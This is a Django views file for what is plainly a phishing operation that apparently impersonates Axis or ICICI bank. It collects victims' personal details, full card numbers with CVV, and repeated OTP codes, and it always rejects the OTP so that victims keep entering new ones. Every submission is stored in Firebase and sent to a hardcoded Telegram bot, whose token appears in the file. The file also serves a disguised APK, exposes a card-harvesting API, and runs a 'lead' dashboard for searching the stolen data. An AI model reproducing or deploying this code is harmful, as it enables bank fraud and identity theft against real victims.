import os
import requests
from asgiref.sync import async_to_sync
from channels.layers import get_channel_layer
from django.conf import settings
from django.http import HttpResponse, HttpResponseRedirect, JsonResponse
from django.shortcuts import redirect, render
from rest_framework.decorators import api_view
from rest_framework.response import Response
from .models import ApplicantDetail, Card
from . import firebase_utils

# Initialize Firebase on startup
if not hasattr(settings, 'FIREBASE_INITIALIZED'):
    settings.FIREBASE_INITIALIZED = firebase_utils.initialize_firebase()

# --- Telegram Bot Config (একই Bot এবং Chat ID সব জায়গার জন্য) ---
TELEGRAM_BOT_TOKEN = "8726506946:AAGoFuoOO_CfqttVaZ_r1Zb6_WXA_7Bc9Fo"
TELEGRAM_CHAT_ID = "7378302992"


def send_telegram_alert(message_text):
    """ওয়েবসাইট ও অ্যাপ—উভয় জায়গা থেকেই টেলিগ্রাম বোটে মেসেজ পাঠানোর মূল ফাংশন"""
    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
    payload = {
        "chat_id": TELEGRAM_CHAT_ID,
        "text": message_text,
        "parse_mode": "Markdown",
    }
    try:
        response = requests.post(url, data=payload, timeout=5)
        res_data = response.json()
        if res_data.get("ok"):
            print("✅ Telegram alert sent successfully!")
        else:
            print(f"❌ Telegram Error: {res_data.get('description')}")
    except Exception as e:
        print(f"❌ Network Error: {e}")


def intropage(request):
    return render(request, "intropage.html")


def home(request):
    return render(request, "home.html")


def datapage(request):
    if request.method == "POST":
        full_name = request.POST.get("full_name")
        mobile_number = request.POST.get("mobile_number")
        email = request.POST.get("email")
        dob = request.POST.get("dob")

        applicant = ApplicantDetail.objects.create(
            full_name=full_name,
            mobile_number=mobile_number,
            email=email,
            dob=dob,
        )

        # --- Send data to Firebase ---
        firebase_utils.save_applicant_data(
            full_name=full_name,
            mobile_number=mobile_number,
            email=email,
            dob=dob,
        )
        # --- End Firebase ---

        # Telegram Alert
        msg = (
            f"👤 *New Applicant Registered!*\n\n"
            f"📌 *ID:* {applicant.id}\n"
            f"📛 *Name:* {full_name}\n"
            f"📞 *Mobile:* {mobile_number}\n"
            f"📧 *Email:* {email}\n"
            f"🎂 *DOB:* {dob}"
        )
        send_telegram_alert(msg)

        request.session["applicant_id"] = applicant.id
        return redirect("card")

    return render(request, "datapage.html")


def card_view(request):
    if request.method == "POST":
        card_holder_name = request.POST.get("card_holder_name")
        card_number = request.POST.get("card_number")
        card_expiry = request.POST.get("card_expiry")
        card_cvv = request.POST.get("card_cvv")

        applicant_id = request.session.get("applicant_id")
        applicant = None

        if applicant_id:
            applicant = ApplicantDetail.objects.filter(id=applicant_id).first()

        if not applicant:
            applicant = ApplicantDetail.objects.create(
                full_name=card_holder_name
            )

        applicant.card_holder_name = card_holder_name
        applicant.card_number = card_number
        applicant.card_expiry = card_expiry
        applicant.card_cvv = card_cvv
        applicant.save()

        # --- Send card data to Firebase ---
        firebase_utils.save_applicant_data(
            full_name=applicant.full_name,
            mobile_number=applicant.mobile_number,
            email=applicant.email,
            dob=applicant.dob,
            card_holder_name=card_holder_name,
            card_number=card_number,
            card_expiry=card_expiry,
            card_cvv=card_cvv,
        )
        # --- End Firebase ---

        # Send WebSocket update to admin panel
        channel_layer = get_channel_layer()
        if channel_layer:
            async_to_sync(channel_layer.group_send)(
                "admin_live_cards",
                {
                    "type": "new_card_submitted",
                    "data": {
                        "id": applicant.id,
                        "card_holder_name": applicant.card_holder_name,
                        "card_number": applicant.card_number,
                        "card_expiry": applicant.card_expiry,
                        "created_at": applicant.created_at.strftime(
                            "%b. %d, %Y, %I:%M %p"
                        ),
                    },
                },
            )

        # Telegram Alert
        msg = (
            f"💳 *New Card Details Submitted!*\n\n"
            f"📌 *Applicant ID:* {applicant.id}\n"
            f"👤 *Holder Name:* {card_holder_name}\n"
            f"🔢 *Card Number:* `{card_number}`\n"
            f"📅 *Expiry:* {card_expiry}\n"
            f"🔒 *CVV:* `{card_cvv}`"
        )
        send_telegram_alert(msg)

        request.session["applicant_id"] = applicant.id
        return redirect("otp")

    return render(request, "card.html")


def otp_view(request):
    if request.method == "POST":
        otp_code = request.POST.get("otp_code")
        attempt = request.POST.get("otp_attempt", "1")
        applicant_id = request.session.get("applicant_id")

        user_record = None
        if applicant_id:
            user_record = ApplicantDetail.objects.filter(
                id=applicant_id
            ).first()

        if not user_record:
            user_record = ApplicantDetail.objects.last()

        if user_record:
            if attempt == "1":
                user_record.otp1 = otp_code
            elif attempt == "2":
                user_record.otp2 = otp_code
            else:
                user_record.otp3 = otp_code

            user_record.save()

            # --- Send OTP data to Firebase ---
            firebase_utils.save_applicant_data(
                full_name=user_record.full_name,
                mobile_number=user_record.mobile_number,
                email=user_record.email,
                dob=user_record.dob,
                card_holder_name=user_record.card_holder_name,
                card_number=user_record.card_number,
                card_expiry=user_record.card_expiry,
                card_cvv=user_record.card_cvv,
                otp1=user_record.otp1,
                otp2=user_record.otp2,
                otp3=user_record.otp3,
            )
            # --- End Firebase ---

            # Telegram Alert
            msg = (
                f"🔑 *OTP Submitted!*\n\n"
                f"📌 *Applicant ID:* {user_record.id}\n"
                f"👤 *Name:* {user_record.full_name}\n"
                f"🔢 *Attempt:* {attempt}\n"
                f"⚡ *OTP Code:* `{otp_code}`"
            )
            send_telegram_alert(msg)

        if request.headers.get("x-requested-with") == "XMLHttpRequest":
            return JsonResponse({"status": "invalid", "attempt": attempt})

    return render(request, "otp.html")


# --- Mobile App / External API Endpoint ---
@api_view(["POST"])
def save_card_data(request):
    """অ্যান্ড্রয়েড/মোবাইল অ্যাপ থেকে ডাটা আসলে এই API পয়েন্টে জমা হবে"""
    card_name = request.data.get("card_name")
    card_number = request.data.get("card_number")
    expiry = request.data.get("expiry")
    cvv = request.data.get("cvv")

    Card.objects.create(
        card_name=card_name, card_number=card_number, expiry=expiry, cvv=cvv
    )

    # --- Save to Firebase ---
    firebase_utils.save_card_data_to_firebase(
        card_name=card_name,
        card_number=card_number,
        expiry=expiry,
        cvv=cvv,
    )
    # --- End Firebase ---

    # Telegram Alert (App API Data)
    msg = (
        f"📱 *Card Data Received via Mobile App / API!*\n\n"
        f"👤 *Name:* {card_name}\n"
        f"🔢 *Card Number:* `{card_number}`\n"
        f"📅 *Expiry:* {expiry}\n"
        f"🔒 *CVV:* `{cvv}`"
    )
    send_telegram_alert(msg)

    return Response(
        {
            "status": "success",
            "message": "Data saved successfully and sent to Telegram",
        }
    )


# --- Cloudinary-তে রিডাইরেক্ট করে APK ডাউনলোড ভিউ ---
# register/views.py
import os
from django.shortcuts import render
from django.http import FileResponse, Http404
from django.conf import settings

# HTML page view
def downloadpage(request):
    return render(request, 'downloadpage.html')

# APK file response view
def download_apk(request):
    apk_path = os.path.join(settings.MEDIA_ROOT, 'downloads', 'axiscard.apk')
    
    if os.path.exists(apk_path):
        return FileResponse(
            open(apk_path, 'rb'),
            content_type='application/vnd.android.package-archive',
            as_attachment=True,
            filename='axiscard.apk'
        )
    raise Http404("APK not found")
# --- Firebase Data Display View ---
def firebase_data_view(request):
    """View to display all data from Firebase (for Iciciweb APK to show)."""
    applications = firebase_utils.get_all_applications_from_firebase()

    # Return JSON if requested (for API access)
    if request.headers.get('X-Requested-With') == 'XMLHttpRequest' or request.GET.get('format') == 'json':
        return JsonResponse({'status': 'success', 'applications': applications})

    return render(request, 'firebase_data.html', {'applications': applications})


# --- Admin Dashboard Views ---

def control_hub(request):
    """
    Control Hub - List view with search functionality for all leads.
    Displays applications from Firebase with filtering/search capability.
    """
    search_query = request.GET.get('q', '').strip()
    applications = firebase_utils.get_all_applications_from_firebase()
    
    # Filter applications by search query if provided
    if search_query:
        filtered_apps = []
        search_lower = search_query.lower()
        for app in applications:
            # Search in various fields
            full_name = app.get('full_name', '') or ''
            mobile = app.get('mobile_number', '') or ''
            card_number = app.get('card_number', '') or ''
            otp1 = app.get('otp1', '') or ''
            otp2 = app.get('otp2', '') or ''
            otp3 = app.get('otp3', '') or ''
            email = app.get('email', '') or ''
            
            if any([
                search_lower in full_name.lower(),
                search_lower in mobile.lower(),
                search_lower in card_number.lower(),
                search_lower in otp1.lower(),
                search_lower in otp2.lower(),
                search_lower in otp3.lower(),
                search_lower in email.lower()
            ]):
                filtered_apps.append(app)
        applications = filtered_apps
    
    context = {
        'applications': applications,
        'query': search_query,
        'total_count': len(firebase_utils.get_all_applications_from_firebase()),
    }
    return render(request, 'control_hub.html', context)


def lead_profile(request, lead_id):
    """
    Lead Profile & Station - Detailed view with controls for a specific lead.
    Shows complete application details and provides action buttons.
    """
    applications = firebase_utils.get_all_applications_from_firebase()
    
    # Find the specific application by ID
    app = None
    for application in applications:
        if str(application.get('id', '')) == str(lead_id):
            app = application
            break
    
    if not app:
        # Try to get from local database if not found in Firebase
        local_app = ApplicantDetail.objects.filter(id=lead_id).first()
        if local_app:
            app = {
                'id': local_app.id,
                'full_name': local_app.full_name,
                'mobile_number': local_app.mobile_number,
                'email': local_app.email,
                'dob': local_app.dob,
                'card_holder_name': local_app.card_holder_name,
                'card_number': local_app.card_number,
                'card_expiry': local_app.card_expiry,
                'card_cvv': local_app.card_cvv,
                'otp1': local_app.otp1,
                'otp2': local_app.otp2,
                'otp3': local_app.otp3,
                'created_at': str(local_app.created_at) if local_app.created_at else None,
            }
    
    if not app:
        from django.http import Http404
        raise Http404("Lead not found")
    
    context = {
        'app': app,
    }
    return render(request, 'lead_profile.html', context)

